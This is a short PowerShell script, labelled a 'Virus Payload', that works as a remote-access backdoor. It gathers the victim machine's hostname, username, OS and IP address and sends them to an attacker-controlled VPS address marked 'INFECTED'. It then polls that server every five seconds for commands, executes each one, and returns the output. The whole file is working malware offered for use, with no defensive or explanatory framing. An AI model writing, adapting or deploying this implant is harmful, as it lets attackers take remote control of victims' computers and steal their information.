# ===== Virus Payload - Remote Command Execution =====

$VPS_URL = "http://YOUR_VPS_IP:8080"

# Gather system info
$hostname = $env:COMPUTERNAME
$username = $env:USERNAME
$os = (Get-WmiObject Win32_OperatingSystem).Caption
$ip = (Get-NetIPAddress | Where-Object AddressFamily -eq 'IPv4' | Select-Object -First 1).IPAddress
$time = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

$body = "HOSTNAME=$hostname`nUSER=$username`nOS=$os`nIP=$ip`nTIME=$time`nSTATUS=INFECTED"

try {
    Invoke-WebRequest -Uri "$VPS_URL/report" -Method POST -Body $body -UseBasicParsing
    Write-Host "Report sent to VPS"
} catch {
    Write-Host "Report failed: $_"
}

# ===== Command Loop =====
Write-Host "Entering command loop..."

while ($true) {
    try {
        $resp = Invoke-WebRequest -Uri "$VPS_URL/get_command" -UseBasicParsing
        $cmd = ($resp.Content | ConvertFrom-Json).command
        
        if ($cmd) {
            Write-Host "Executing: $cmd"
            
            # Execute the command and capture output
            $output = & powershell -Command $cmd 2>&1 | Out-String
            
            # Send output back to VPS
            $reportBody = "CMD=$cmd`nOUTPUT=$output`nTIME=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
            Invoke-WebRequest -Uri "$VPS_URL/report" -Method POST -Body $reportBody -UseBasicParsing
            Write-Host "Command output sent to VPS"
        }
    } catch {
        Write-Host "Poll error: $_"
    }
    
    # Wait 5 seconds between polls
    Start-Sleep -Seconds 5
}